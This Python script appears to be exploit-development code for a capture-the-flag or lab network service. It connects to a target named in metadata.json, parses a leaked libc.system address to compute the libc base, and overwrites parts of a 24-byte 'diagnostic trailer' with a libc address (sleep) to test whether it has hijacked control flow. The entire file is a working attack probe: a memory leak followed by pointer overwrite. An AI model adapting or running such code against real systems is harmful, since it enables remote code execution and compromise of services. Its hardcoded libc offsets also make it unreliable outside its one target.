import socket
import struct
import re
import json
import time

def get_target():
    with open('metadata.json') as f:
        d = json.load(f)
    entry = d.get('instance_info', {}).get('active_instance')
    parts = entry.split()
    return parts[1], int(parts[2])

def recv_until(s, delim):
    buf = b""
    while delim not in buf:
        chunk = s.recv(1)
        if not chunk:
            break
        buf += chunk
    return buf

def p64(val):
    return struct.pack('<Q', val)

def test_target(offset, target_addr):
    host, port = get_target()
    s = socket.socket()
    s.settimeout(2.0)
    s.connect((host, port))

    banner = recv_until(s, b'gateway> ').decode('latin1')
    m_sys = re.search(r'libc\.system @ (0x[0-9a-fA-F]+)', banner)
    system_addr = int(m_sys.group(1), 16)
    libc_base = system_addr - 0x50d70

    s.sendall(b'ping\n')
    recv_until(s, b'diagnostic message (line): ')
    s.sendall(b'hello\n')
    recv_until(s, b'send 24-byte diagnostic trailer:\n')

    payload = bytearray(24)
    payload[offset:offset+8] = p64(target_addr(libc_base))
    s.sendall(bytes(payload))

    recv_until(s, b'pipeline flushed.\n')
    
    # Check if socket is still open or closed immediately
    t0 = time.time()
    try:
        data = s.recv(1024)
        dt = time.time() - t0
        print(f"Offset {offset}: closed after {dt:.3f}s, recv: {repr(data)}")
    except socket.timeout:
        dt = time.time() - t0
        print(f"[!] Offset {offset}: TIMED OUT after {dt:.3f}s -> STILL ALIVE!")
    s.close()

print("Testing sleep (libc_base + 0xea570)...")
for off in [0, 8, 16]:
    test_target(off, lambda lbase: lbase + 0xea570)
